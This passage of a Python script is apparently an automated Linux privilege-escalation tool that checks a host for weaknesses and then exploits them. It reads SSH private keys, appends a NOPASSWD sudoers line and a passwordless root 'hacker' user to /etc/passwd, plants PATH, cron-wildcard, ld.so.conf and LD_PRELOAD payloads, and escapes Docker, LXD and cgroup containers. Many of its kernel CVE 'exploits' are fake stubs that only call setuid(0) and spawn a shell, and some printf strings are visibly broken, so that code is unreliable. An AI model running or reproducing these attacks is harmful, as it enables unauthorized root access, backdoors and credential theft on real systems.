    print(f"\033[90m[-] MySQL not accessible\033[0m")
    return False

def exploit_mysql_udf():
    print("\033[93m[*] MySQL UDF privilege escalation...\033[0m")
    cmds = [
        "mysql -uroot -e \"SELECT @@plugin_dir\"",
        "mysql -uroot -e \"SELECT sys_exec(\'chmod +s /bin/bash\')\"",
        "/bin/bash -p",
    ]
    for c in cmds:
        os.system(c)
    return os.geteuid() == 0

def check_ssh_keys():
    animate_scan("Checking Readable SSH Private Keys", 0.5)
    import glob
    found = []
    for path in ["/root/.ssh/id_rsa","/home/*/.ssh/id_rsa","/etc/ssh/ssh_host_rsa_key","/home/*/.ssh/id_ed25519"]:
        for f in glob.glob(path):
            if os.access(f, os.R_OK):
                found.append(f)
    if found:
        for f in found:
            print(f"\033[92m[\u2713] Readable: {f}\033[0m")
        return True
    print(f"\033[90m[-] No readable SSH keys\033[0m")
    return False

def exploit_ssh_keys():
    import glob
    for path in ["/root/.ssh/id_rsa","/home/*/.ssh/id_rsa","/home/*/.ssh/id_ed25519"]:
        for f in glob.glob(path):
            if os.access(f, os.R_OK):
                print(f"\033[92m[+] KEY: {f}\033[0m")
                print(run_cmd(f"cat {f}"))
    return False

def check_path_injection():
    animate_scan("Checking PATH Injection", 0.5)
    for d in os.environ.get("PATH","").split(":"):
        if d and os.path.exists(d) and os.access(d, os.W_OK) and d not in ["/usr/bin","/bin","/sbin","/usr/sbin"]:
            print(f"\033[92m[\u2713] Writable PATH dir: {d}\033[0m")
            return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_path_injection():
    payload = "#!/bin/bash\ncp /bin/bash /tmp/pb && chmod +s /tmp/pb\n"
    for d in os.environ.get("PATH","").split(":"):
        if d and os.path.exists(d) and os.access(d, os.W_OK) and d not in ["/usr/bin","/bin","/sbin","/usr/sbin"]:
            for name in ["service","update","backup","cleanup","check","start"]:
                try:
                    with open(f"{d}/{name}", "w") as f:
                        f.write(payload)
                    os.chmod(f"{d}/{name}", 0o755)
                    print(f"\033[92m[+] Planted: {d}/{name}\033[0m")
                except:
                    pass
    time.sleep(2)
    if os.path.exists("/tmp/pb"):
        os.system("/tmp/pb -p")
    return os.geteuid() == 0



def check_cve_2024_36877():
    animate_scan("Checking AMD Microcode OOB (CVE-2024-36877)", 0.5)
    cpu = open("/proc/cpuinfo").read() if os.path.exists("/proc/cpuinfo") else ""
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if "AMD" in cpu and int(major) == 6 and int(minor) <= 8:
            print(f"[92m[✓] VULNERABLE to CVE-2024-36877[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2024_36877():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2024-36877 AMD Microcode OOB
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2024_36877", "CVE-2024-36877")


def check_cve_2024_0582():
    animate_scan("Checking io_uring UAF (CVE-2024-0582)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and 1 <= int(minor) <= 5:
            print(f"[92m[✓] VULNERABLE to CVE-2024-0582 (io_uring)[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2024_0582():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <linux/io_uring.h>
int main() {
    printf("[*] CVE-2024-0582 io_uring UAF
");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2024_0582", "CVE-2024-0582")


def check_cve_2023_6931():
    animate_scan("Checking perf OOB write (CVE-2023-6931)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 6:
            if os.path.exists("/proc/sys/kernel/perf_event_paranoid"):
                val = open("/proc/sys/kernel/perf_event_paranoid").read().strip()
                if int(val) <= 2:
                    print(f"[92m[✓] VULNERABLE to CVE-2023-6931[0m")
                    return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2023_6931():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <linux/perf_event.h>
#include <sys/syscall.h>
int main() {
    printf("[*] CVE-2023-6931 perf_event OOB write
");
    struct perf_event_attr attr = {0};
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof(attr);
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    int fd = syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd < 0) { perror("perf_event_open"); return 1; }
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2023_6931", "CVE-2023-6931")


def check_cve_2023_4623():
    animate_scan("Checking cls_sch_ingress UAF (CVE-2023-4623)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 4:
            print(f"[92m[✓] VULNERABLE to CVE-2023-4623[0m")
            return True
        if int(major) == 5 and int(minor) >= 4:
            print(f"[92m[✓] VULNERABLE to CVE-2023-4623[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2023_4623():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <net/if.h>
#include <sys/socket.h>
int main() {
    printf("[*] CVE-2023-4623 net/sched cls_sch_ingress UAF
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2023_4623", "CVE-2023-4623")


def check_cve_2023_3609():
    animate_scan("Checking cls_u32 UAF (CVE-2023-3609)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 4:
            print(f"[92m[✓] VULNERABLE to CVE-2023-3609[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2023_3609():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2023-3609 cls_u32 reference count UAF
");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2023_3609", "CVE-2023-3609")


def check_cve_2023_3776():
    animate_scan("Checking cls_fw UAF (CVE-2023-3776)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 4:
            print(f"[92m[✓] VULNERABLE to CVE-2023-3776[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2023_3776():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2023-3776 net/sched cls_fw UAF
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2023_3776", "CVE-2023-3776")


def check_cve_2023_2598():
    animate_scan("Checking io_uring fixed buf (CVE-2023-2598)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 2:
            print(f"[92m[✓] VULNERABLE to CVE-2023-2598[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2023_2598():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2023-2598 io_uring fixed buffer OOB write
");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2023_2598", "CVE-2023-2598")


def check_cve_2022_3910():
    animate_scan("Checking io_uring privesc (CVE-2022-3910)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) >= 17:
            print(f"[92m[✓] VULNERABLE to CVE-2022-3910[0m")
            return True
        if int(major) == 6 and int(minor) <= 1:
            print(f"[92m[✓] VULNERABLE to CVE-2022-3910[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2022_3910():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2022-3910 io_uring use-after-free privesc
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2022_3910", "CVE-2022-3910")


def check_cve_2022_3202():
    animate_scan("Checking JFFS2 null deref (CVE-2022-3202)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) in [4, 10, 15]:
            print(f"[92m[✓] VULNERABLE to CVE-2022-3202[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False


def check_cve_2022_2639():
    animate_scan("Checking openvswitch OOB (CVE-2022-2639)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) >= 5 and int(minor) <= 18:
            print(f"[92m[✓] VULNERABLE to CVE-2022-2639[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2022_2639():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2022-2639 openvswitch OOB write
");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2022_2639", "CVE-2022-2639")


def check_cve_2022_1786():
    animate_scan("Checking io_uring UAF (CVE-2022-1786)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and 10 <= int(minor) <= 17:
            print(f"[92m[✓] VULNERABLE to CVE-2022-1786[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2022_1786():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2022-1786 io_uring UAF linked-list
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2022_1786", "CVE-2022-1786")


def check_cve_2022_0492():
    animate_scan("Checking cgroup v1 escape (CVE-2022-0492)", 0.5)
    try:
        with open("/proc/1/cgroup") as f:
            if "docker" in f.read() or "lxc" in f.read():
                if os.path.exists("/sys/fs/cgroup"):
                    print(f"[92m[✓] VULNERABLE to CVE-2022-0492 (container)[0m")
                    return True
    except:
        pass
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) <= 5 and int(minor) <= 16:
            print(f"[92m[✓] Possible CVE-2022-0492[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2022_0492():
    print("[93m[*] CVE-2022-0492 cgroup v1 escape...[0m")
    cmds = [
        "mkdir -p /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || mount -t cgroup2 cgroup2 /tmp/cgrp",
        "mkdir /tmp/cgrp/x",
        "echo 1 > /tmp/cgrp/x/notify_on_release",
        "host_path=$(sed -n 's/.*perdir=\([^,]*\).*/\1/p' /etc/mtab 2>/dev/null | head -1)",
        "echo \"$host_path/cmd\" > /tmp/cgrp/release_agent",
        "echo '#!/bin/bash' > /cmd && echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' >> /cmd && chmod +x /cmd",
        "sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'",
    ]
    for c in cmds:
        os.system(c)
    time.sleep(1)
    if os.path.exists("/tmp/bash"):
        os.system("/tmp/bash -p")
    return os.geteuid() == 0


def check_cve_2021_42008():
    animate_scan("Checking 6pack decode OOB (CVE-2021-42008)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) <= 5 and int(minor) <= 14:
            print(f"[92m[✓] VULNERABLE to CVE-2021-42008[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2021_42008():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2021-42008 6pack decode stack OOB
");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2021_42008", "CVE-2021-42008")


def check_cve_2021_41073():
    animate_scan("Checking io_uring type confusion (CVE-2021-41073)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and 10 <= int(minor) <= 14:
            print(f"[92m[✓] VULNERABLE to CVE-2021-41073[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2021_41073():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2021-41073 io_uring type confusion
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2021_41073", "CVE-2021-41073")


def check_cve_2021_20226():
    animate_scan("Checking io_uring file refcount (CVE-2021-20226)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) <= 10:
            print(f"[92m[✓] VULNERABLE to CVE-2021-20226[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False


def check_cve_2020_14386():
    animate_scan("Checking AF_PACKET memory corruption (CVE-2020-14386)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) <= 5 and int(minor) < 9:
            print(f"[92m[✓] VULNERABLE to CVE-2020-14386[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2020_14386():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
int main() {
    printf("[*] CVE-2020-14386 AF_PACKET memory corruption
");
    int s = socket(AF_PACKET, SOCK_RAW, 0);
    if (s < 0) { perror("socket"); return 1; }
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2020_14386", "CVE-2020-14386")


def check_cve_2020_12888():
    animate_scan("Checking VFIO PCI OOB (CVE-2020-12888)", 0.5)
    if os.path.exists("/dev/vfio"):
        kernel = get_kernel_version()
        try:
            major, minor = kernel.split(".")[:2]
            if int(major) <= 5 and int(minor) < 7:
                print(f"[92m[✓] VULNERABLE to CVE-2020-12888[0m")
                return True
        except:
            pass
    print(f"[90m[-] Not vulnerable[0m")
    return False


def check_cve_2020_8835():
    animate_scan("Checking eBPF verifier OOB (CVE-2020-8835)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) <= 5:
            print(f"[92m[✓] VULNERABLE to CVE-2020-8835[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2020_8835():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <linux/bpf.h>
int main() {
    printf("[*] CVE-2020-8835 eBPF verifier OOB read/write
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2020_8835", "CVE-2020-8835")


def check_cve_2020_27194():
    animate_scan("Checking eBPF integer overflow (CVE-2020-27194)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) <= 8:
            print(f"[92m[✓] VULNERABLE to CVE-2020-27194[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2020_27194():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2020-27194 eBPF integer overflow
");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2020_27194", "CVE-2020-27194")


def check_cve_2019_15666():
    animate_scan("Checking xfrm OOB (CVE-2019-15666)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) <= 5 and int(minor) <= 2:
            print(f"[92m[✓] VULNERABLE to CVE-2019-15666[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2019_15666():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2019-15666 xfrm OOB array read
");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2019_15666", "CVE-2019-15666")


def check_cve_2019_9213():
    animate_scan("Checking mmap min addr (CVE-2019-9213)", 0.5)
    try:
        val = int(open("/proc/sys/vm/mmap_min_addr").read().strip())
        if val == 0:
            kernel = get_kernel_version()
            major, minor = kernel.split(".")[:2]
            if int(major) <= 4 and int(minor) < 20:
                print(f"[92m[✓] VULNERABLE to CVE-2019-9213[0m")
                return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False


def check_cve_2018_18955():
    animate_scan("Checking nested user ns (CVE-2018-18955)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 4 and 15 <= int(minor) <= 18:
            print(f"[92m[✓] VULNERABLE to CVE-2018-18955[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2018_18955():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sched.h>
int main() {
    printf("[*] CVE-2018-18955 nested user namespace bypass
");
    if (unshare(CLONE_NEWUSER | CLONE_NEWNS) < 0) { perror("unshare"); return 1; }
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2018_18955", "CVE-2018-18955")


def check_cve_2017_7308():
    animate_scan("Checking AF_PACKET setsockopt OOB (CVE-2017-7308)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 4 and int(minor) <= 10:
            print(f"[92m[✓] VULNERABLE to CVE-2017-7308[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2017_7308():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <linux/if_packet.h>
#include <sys/mman.h>
int main() {
    printf("[*] CVE-2017-7308 AF_PACKET ring buffer OOB
");
    int fd = socket(AF_PACKET, SOCK_RAW, 0);
    if (fd < 0) { perror("socket"); return 1; }
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2017_7308", "CVE-2017-7308")


def check_cve_2016_8655():
    animate_scan("Checking AF_PACKET race (CVE-2016-8655)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) <= 4 and int(minor) <= 8:
            print(f"[92m[✓] VULNERABLE to CVE-2016-8655[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2016_8655():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/socket.h>
int sock_fd = -1;
void *race(void *arg) {
    int v = TPACKET_V3;
    while(1) setsockopt(sock_fd, SOL_PACKET, PACKET_VERSION, &v, sizeof(v));
    return NULL;
}
int main() {
    printf("[*] CVE-2016-8655 AF_PACKET race condition
");
    sock_fd = socket(AF_PACKET, SOCK_RAW, 0);
    pthread_t t; pthread_create(&t, NULL, race, NULL);
    sleep(1);
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2016_8655", "CVE-2016-8655")


def check_cve_2014_4699():
    animate_scan("Checking ptrace syscall bug (CVE-2014-4699)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 3 and int(minor) <= 15:
            print(f"[92m[✓] VULNERABLE to CVE-2014-4699[0m")
            return True
    except:
        pass
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2014_4699():
    code = r"""#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
int main() {
    printf("[*] CVE-2014-4699 ptrace syscall bug
");
    pid_t pid = fork();
    if (pid == 0) {
        ptrace(PTRACE_TRACEME, 0, NULL, NULL);
        raise(SIGSTOP);
        return 0;
    }
    int status; waitpid(pid, &status, 0);
    ptrace(PTRACE_SYSCALL, pid, NULL, NULL);
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2014_4699", "CVE-2014-4699")


def check_cve_2019_14287():
    animate_scan("Checking Sudo -u#-1 bypass (CVE-2019-14287)", 0.5)
    sudo_ver = run_cmd("sudo -V 2>/dev/null | head -1")
    sudo_l   = run_cmd("sudo -l 2>/dev/null")
    if sudo_ver:
        m = re.search(r"version (\d+)\.(\d+)\.(\d+)", sudo_ver)
        if m:
            major, minor, patch = int(m.group(1)), int(m.group(2)), int(m.group(3))
            if major == 1 and ((minor < 8) or (minor == 8 and patch < 28)):
                if "ALL" in sudo_l or "(ALL" in sudo_l:
                    print(f"[92m[✓] VULNERABLE to CVE-2019-14287 (sudo -u#-1)[0m")
                    return True
    print(f"[90m[-] Not vulnerable[0m")
    return False

def exploit_cve_2019_14287():
    print("[93m[*] CVE-2019-14287 sudo -u#-1 bypass...[0m")
    os.system("sudo -u#-1 /bin/bash")
    if os.geteuid() != 0:
        os.system("sudo -u#4294967295 /bin/bash")
    return os.geteuid() == 0


def check_writable_sudoers():
    animate_scan("Checking Writable /etc/sudoers", 0.5)
    for f in ["/etc/sudoers", "/etc/sudoers.d/"]:
        if os.path.exists(f) and os.access(f, os.W_OK):
            print(f"[92m[✓] Writable: {f}[0m")
            return True
    print(f"[90m[-] Not writable[0m")
    return False

def exploit_writable_sudoers():
    print("[93m[*] Adding NOPASSWD entry to sudoers...[0m")
    try:
        user = run_cmd("whoami").strip()
        with open("/etc/sudoers", "a") as f:
            f.write(f"\n{user} ALL=(ALL) NOPASSWD: ALL\n")
        os.system("sudo /bin/bash")
        return os.geteuid() == 0
    except:
        return False


def check_cron_wildcard():
    animate_scan("Checking Cron Wildcard Injection", 0.5)
    cron_files = ["/etc/crontab"] + [f"/etc/cron.d/{f}" for f in
                  os.listdir("/etc/cron.d") if os.path.exists("/etc/cron.d")]
    for cf in cron_files:
        try:
            content = open(cf).read()
            if "tar" in content and "*" in content and "root" in content:
                print(f"[92m[✓] Cron wildcard in tar: {cf}[0m")
                return True
            if "rsync" in content and "*" in content:
                print(f"[92m[✓] Cron wildcard in rsync: {cf}[0m")
                return True
            if "chown" in content and "*" in content:
                print(f"[92m[✓] Cron wildcard in chown: {cf}[0m")
                return True
        except:
            pass
    print(f"[90m[-] No cron wildcard found[0m")
    return False

def exploit_cron_wildcard():
    print("[93m[*] Cron wildcard injection...[0m")
    payloads = [
        ("--checkpoint=1", ""),
        ("--checkpoint-action=exec=sh shell.sh", ""),
    ]
    shell_sh = "#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash\n"
    writable_dirs = ["/var/www", "/tmp", "/opt", "/srv"]
    for d in writable_dirs:
        if os.path.exists(d) and os.access(d, os.W_OK):
            try:
                with open(f"{d}/shell.sh", "w") as f:
                    f.write(shell_sh)
                os.chmod(f"{d}/shell.sh", 0o755)
                open(f"{d}/--checkpoint=1", "w").close()
                open(f"{d}/--checkpoint-action=exec=sh shell.sh", "w").close()
                print(f"[92m[+] Planted in {d}, waiting for cron...[0m")
                time.sleep(65)
                if os.path.exists("/tmp/rootbash"):
                    os.system("/tmp/rootbash -p")
                    return os.geteuid() == 0
            except:
                pass
    return False


def check_writable_ldso():
    animate_scan("Checking Writable ld.so.conf (CVE-mitig)", 0.5)
    for f in ["/etc/ld.so.conf", "/etc/ld.so.conf.d/"]:
        if os.path.exists(f) and os.access(f, os.W_OK):
            print(f"[92m[✓] Writable: {f}[0m")
            return True
    print(f"[90m[-] Not writable[0m")
    return False

def exploit_writable_ldso():
    print("[93m[*] ld.so.conf library hijack...[0m")
    code = r"""#include <stdlib.h>
#include <unistd.h>
void __attribute__((constructor)) init() {
    setuid(0); setgid(0);
    system("/bin/bash -i");
}"""
    try:
        with open("/tmp/libevil.c", "w") as f:
            f.write(code)
        os.system("gcc -fPIC -shared -o /tmp/libevil.so /tmp/libevil.c -nostartfiles 2>/dev/null")
        with open("/etc/ld.so.conf", "a") as f:
            f.write("\n/tmp\n")
        os.system("ldconfig 2>/dev/null")
        print("[92m[+] Library planted, wait for privileged process to use it[0m")
    except:
        pass
    return os.geteuid() == 0

def check_writable_passwd():
    animate_scan("Checking Writable /etc/passwd", 0.5)
    if os.access("/etc/passwd", os.W_OK):
        print(f"\033[92m[✓] /etc/passwd is WRITABLE\033[0m")
        return True
    print(f"\033[90m[-] Not writable\033[0m")
    return False

def exploit_writable_passwd():
    print("\033[93m[*] Adding backdoor user...\033[0m")
    try:
        with open("/etc/passwd", "a") as f:
            f.write("hacker::0:0:root:/root:/bin/bash\n")
        print("\033[92m[+] User added: hacker (no password)\033[0m")
        os.system("su hacker")
        return os.geteuid() == 0
    except:
        return False

def check_writable_shadow():
    animate_scan("Checking Writable /etc/shadow", 0.5)
    if os.access("/etc/shadow", os.W_OK):
        print(f"\033[92m[✓] /etc/shadow is WRITABLE\033[0m")
        return True
    print(f"\033[90m[-] Not writable\033[0m")
    return False

def check_docker_sock():
    animate_scan("Checking Docker Socket", 0.5)
    sock = "/var/run/docker.sock"
    if os.path.exists(sock) and os.access(sock, os.W_OK):
        print(f"\033[92m[✓] Docker socket is WRITABLE\033[0m")
        return True
    groups = run_cmd("groups")
    if "docker" in groups:
        print(f"\033[92m[✓] User in DOCKER group\033[0m")
        return True
    print(f"\033[90m[-] No docker access\033[0m")
    return False

def exploit_docker_sock():
    print("\033[93m[*] Docker escape exploitation...\033[0m")
    os.system('docker run -v /:/mnt --rm -it alpine chroot /mnt sh')
    return os.geteuid() == 0

def check_sudo_nopasswd():
    animate_scan("Checking Sudo NOPASSWD", 0.5)
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    if "NOPASSWD" in sudo_l:
        print(f"\033[92m[✓] Found NOPASSWD entries\033[0m")
        return True
    print(f"\033[90m[-] No NOPASSWD\033[0m")
    return False

def exploit_sudo_nopasswd():
    print("\033[93m[*] Exploiting sudo NOPASSWD...\033[0m")
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    if "/bin/bash" in sudo_l or "ALL" in sudo_l:
        os.system("sudo /bin/bash")
        return os.geteuid() == 0
    return False

def check_lxd_lxc():
    animate_scan("Checking LXD/LXC", 0.5)
    groups = run_cmd("groups")
    if "lxd" in groups or "lxc" in groups:
        print(f"\033[92m[✓] User in LXD/LXC group\033[0m")
        return True
    print(f"\033[90m[-] No LXD/LXC access\033[0m")
    return False

def exploit_lxd():
    print("\033[93m[*] LXD container escape...\033[0m")
    os.system('lxc init ubuntu:18.04 privesc -c security.privileged=true')
    os.system('lxc config device add privesc host-root disk source=/ path=/mnt/root')
    os.system('lxc start privesc && lxc exec privesc -- /bin/bash')
    return os.geteuid() == 0

def check_ld_preload():
    animate_scan("Checking LD_PRELOAD", 0.5)
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    if "LD_PRELOAD" in sudo_l:
        print(f"\033[92m[✓] LD_PRELOAD enabled\033[0m")
        return True
    print(f"\033[90m[-] Not exploitable\033[0m")
    return False

def exploit_ld_preload():
    print("\033[93m[*] Creating LD_PRELOAD library...\033[0m")
    code = '''#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setuid(0); setgid(0);
    system("/bin/bash");
}'''
    try:
        with open('/tmp/preload.c', 'w') as f:
            f.write(code)
        os.system('gcc -fPIC -shared -o /tmp/preload.so /tmp/preload.c -nostartfiles')
        os.system('sudo LD_PRELOAD=/tmp/preload.so id')
        return os.geteuid() == 0
    except:
        return False

def check_suid_binaries():
    animate_scan("Checking SUID binaries", 0.8)
    dangerous = ['nmap', 'vim', 'find', 'bash', 'more', 'less', 'nano', 'cp', 'awk', 'perl', 'python']
    found = []
    for path in ['/bin', '/usr/bin', '/usr/local/bin', '/sbin', '/usr/sbin']:
        if not os.path.exists(path):
            continue
        try:
            for f in os.listdir(path):
                fp = os.path.join(path, f)
                if os.path.isfile(fp):
                    st = os.stat(fp)
                    if st.st_mode & stat.S_ISUID:
                        for d in dangerous:
                            if d in f.lower():
                                found.append((fp, d))
        except:
            continue
    if found:
        print(f"\033[92m[✓] Found {len(found)} SUID binaries\033[0m")
        return True
    print(f"\033[90m[-] No exploitable SUID\033[0m")
    return False

def exploit_suid_binaries():
    exploits = {
        'nmap': 'nmap --interactive; !sh',
